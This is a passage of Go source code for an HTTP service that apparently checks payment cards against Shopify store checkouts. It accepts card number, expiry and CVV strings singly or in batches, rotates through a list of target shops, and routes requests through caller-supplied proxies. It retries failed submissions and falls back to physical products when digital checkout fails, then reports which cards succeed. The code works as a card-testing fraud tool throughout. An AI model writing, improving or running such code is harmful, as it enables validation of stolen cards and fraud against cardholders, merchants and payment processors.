		for _, e := range errs {
			em, ok := e.(map[string]interface{})
			if !ok {
				continue
			}
			code := fmt.Sprintf("%v", em["code"])
			locMsg := fmt.Sprintf("%v", em["localizedMessage"])
			nonLocMsg := fmt.Sprintf("%v", em["nonLocalizedMessage"])
			if code == "<nil>" {
				code = ""
			}
			combinedLower := strings.ToLower(locMsg + " " + nonLocMsg + " " + code)

			isRequiredArtifacts := code == "REQUIRED_ARTIFACTS_UNAVAILABLE"
			if isRequiredArtifacts && !requiresShipping && !triedDigital {
				time.Sleep(1 * time.Second)
				raCopy := deepCopyMap(submitVars)
				raData := map[string]interface{}{"id": opIDSubmitForCompletion, "variables": raCopy, "operationName": "SubmitForCompletion"}
				_, raTxt, _ := doGQLRequest(client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, raData)
				if raTxt != "" {
					var raJ map[string]interface{}
					if json.Unmarshal([]byte(raTxt), &raJ) == nil {
						if raR := navMap(raJ, "data", "submitForCompletion"); raR != nil {
							raT := fmt.Sprintf("%v", raR["__typename"])
							if raT == "SubmitSuccess" || raT == "SubmitAlreadyAccepted" || raT == "SubmittedForCompletion" || raT == "SubmitSuccessWithReceipt" {
								out := evalRetrySubmit(raR, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency)
								out.Site = ourl
								return out
							}
						}
					}
				}
				physProd, physErr := fetchProductsPhysical(ourl, proxyStr)
				if physErr == nil && physProd != nil && physProd.VariantID != "" {
					return processCardFull(cc, mes, ano, cvv, siteURL, physProd, proxyStr, true)
				}
				return CheckResult{false, "No delivery available (site ships locally only)", gateway, totalPrice, currency, ourl, nil}
			}

			if firstCode == "" {
				if code != "" {
					firstCode = code
				} else if locMsg != "" && locMsg != "<nil>" {
					firstMsg = locMsg
				}
			}
			_ = combinedLower
		}
		if firstCode != "" {
			return CheckResult{false, sanitizeMsg(extractCleanResponse(firstCode)), gateway, totalPrice, currency, ourl, nil}
		}
		if firstMsg != "" {
			return CheckResult{false, sanitizeMsg(extractCleanResponse(firstMsg)), gateway, totalPrice, currency, ourl, nil}
		}
		return CheckResult{false, sanitizeMsg(extractCleanResponse(submitText)), gateway, totalPrice, currency, ourl, nil}

	case "Throttled":
		return CheckResult{false, "THROTTLED", gateway, totalPrice, currency, ourl, nil}

	default:
		return CheckResult{false, extractCleanResponse(submitText), gateway, totalPrice, currency, ourl, nil}
	}
}

// JSON navigation helpers
func navMap(m interface{}, keys ...string) map[string]interface{} {
	cur, ok := m.(map[string]interface{})
	if !ok {
		return nil
	}
	for _, k := range keys {
		next, ok := cur[k]
		if !ok {
			return nil
		}
		cur, ok = next.(map[string]interface{})
		if !ok {
			return nil
		}
	}
	return cur
}

func navSlice(m interface{}, keys ...string) []interface{} {
	cur, ok := m.(map[string]interface{})
	if !ok {
		return nil
	}
	last := keys[len(keys)-1]
	for _, k := range keys[:len(keys)-1] {
		next, ok := cur[k]
		if !ok {
			return nil
		}
		cur, ok = next.(map[string]interface{})
		if !ok {
			return nil
		}
	}
	sl, _ := cur[last].([]interface{})
	return sl
}

func deepCopyMap(m map[string]interface{}) map[string]interface{} {
	b, _ := json.Marshal(m)
	var out map[string]interface{}
	json.Unmarshal(b, &out)
	return out
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// HTTP API handlers
func writeJSON(w http.ResponseWriter, status int, payload interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(status)
	_ = json.NewEncoder(w).Encode(payload)
}

func handleSingleCheck(w http.ResponseWriter, r *http.Request) {
	q := r.URL.Query()
	proxyStr := q.Get("proxy")
	siteOverride := q.Get("site")

	rawCard := q.Get("cc")
	if rawCard == "" {
		// Support GET /?cc|mm|yy|cvv&proxy=...
		rawCard = r.URL.RawQuery
		if idx := strings.Index(rawCard, "&"); idx != -1 {
			rawCard = rawCard[:idx]
		}
		rawCard, _ = url.QueryUnescape(rawCard)
	}

	cc, mes, ano, cvv, ok := parseCardString(rawCard)
	if !ok {
		writeJSON(w, http.StatusBadRequest, map[string]interface{}{
			"success":  false,
			"response": "INVALID_CARD_FORMAT (expected cc|mm|yy|cvv)",
		})
		return
	}

	siteURL, err := pickSite(siteOverride)
	if err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]interface{}{
			"success":  false,
			"response": err.Error(),
		})
		return
	}

	select {
	case workerSem <- struct{}{}:
	default:
		writeJSON(w, http.StatusServiceUnavailable, map[string]interface{}{
			"success":  false,
			"response": "SERVER_BUSY_503",
		})
		return
	}
	activeWorkers.Add(1)
	defer func() {
		activeWorkers.Add(-1)
		<-workerSem
	}()

	var res CheckResult
	for attempt := 0; attempt < maxRetries; attempt++ {
		targetSite := siteURL
		if siteOverride == "" {
			if s, e := pickSite(""); e == nil {
				targetSite = s
			}
		}
		res = processCard(cc, mes, ano, cvv, targetSite, proxyStr)
		if res.Success || !strings.Contains(strings.ToLower(res.Response), "site error") {
			break
		}
	}
	writeJSON(w, http.StatusOK, res)
}

type batchRequest struct {
	Cards []string `json:"cards"`
	Site  string   `json:"site"`
	Proxy string   `json:"proxy"`
}

func handleBatchCheck(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "POST required"})
		return
	}
	var req batchRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		writeJSON(w, http.StatusBadRequest, map[string]string{"error": "invalid JSON"})
		return
	}
	maxBatch := 50
	if v, err := strconv.Atoi(os.Getenv("MAX_BATCH")); err == nil && v > 0 {
		maxBatch = v
	}
	if len(req.Cards) == 0 || len(req.Cards) > maxBatch {
		writeJSON(w, http.StatusBadRequest, map[string]string{"error": fmt.Sprintf("cards count must be 1..%d", maxBatch)})
		return
	}

	results := make([]CheckResult, len(req.Cards))
	var wg sync.WaitGroup
	sem := make(chan struct{}, batchWorkers)

	for i, raw := range req.Cards {
		i, raw := i, raw
		wg.Add(1)
		go func() {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()

			select {
			case workerSem <- struct{}{}:
			default:
				results[i] = CheckResult{false, "SERVER_BUSY_503", "Shopify Payments", "0.00", "USD", req.Site, nil}
				return
			}
			activeWorkers.Add(1)
			defer func() {
				activeWorkers.Add(-1)
				<-workerSem
			}()

			cc, mes, ano, cvv, ok := parseCardString(raw)
			if !ok {
				results[i] = CheckResult{false, "INVALID_CARD_FORMAT", "Shopify Payments", "0.00", "USD", req.Site, nil}
				return
			}
			siteURL, err := pickSite(req.Site)
			if err != nil {
				results[i] = CheckResult{false, err.Error(), "Shopify Payments", "0.00", "USD", "", nil}
				return
			}
			results[i] = processCard(cc, mes, ano, cvv, siteURL, req.Proxy)
		}()
	}
	wg.Wait()
	writeJSON(w, http.StatusOK, map[string]interface{}{
		"count":   len(results),
		"results": results,
	})
}

func handleHealth(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, http.StatusOK, map[string]interface{}{
		"status":         "ok",
		"uptime_seconds": int(time.Since(apiStartTime).Seconds()),
		"active_workers": activeWorkers.Load(),
		"max_workers":    maxWorkers,
		"goroutines":     runtime.NumGoroutine(),
		"sites_loaded":   len(getSites()),
	})
}

func main() {
	if loaded := loadSites(); len(loaded) > 0 {
		setSites(loaded)
		log.Printf("Loaded %d sites", len(loaded))
	} else if envSite := strings.TrimSpace(os.Getenv("DEFAULT_SITE")); envSite != "" {
		setSites([]string{envSite})
	}

	port := os.Getenv("PORT")
	if port == "" {
		port = "8081"
	}
	addr := "0.0.0.0:" + port

	mux := http.NewServeMux()
	mux.HandleFunc("/", handleSingleCheck)
	mux.HandleFunc("/batch", handleBatchCheck)
	mux.HandleFunc("/health", handleHealth)

	srv := &http.Server{
		Addr:              addr,
		Handler:           mux,
		ReadHeaderTimeout: 10 * time.Second,
	}

	go func() {
		log.Printf("API listening on http://%s", addr)
		if err := srv.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			log.Fatalf("server error: %v", err)
		}
	}()

	stop := make(chan os.Signal, 1)
	signal.Notify(stop, syscall.SIGINT, syscall.SIGTERM)
	<-stop

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	_ = srv.Shutdown(ctx)
}
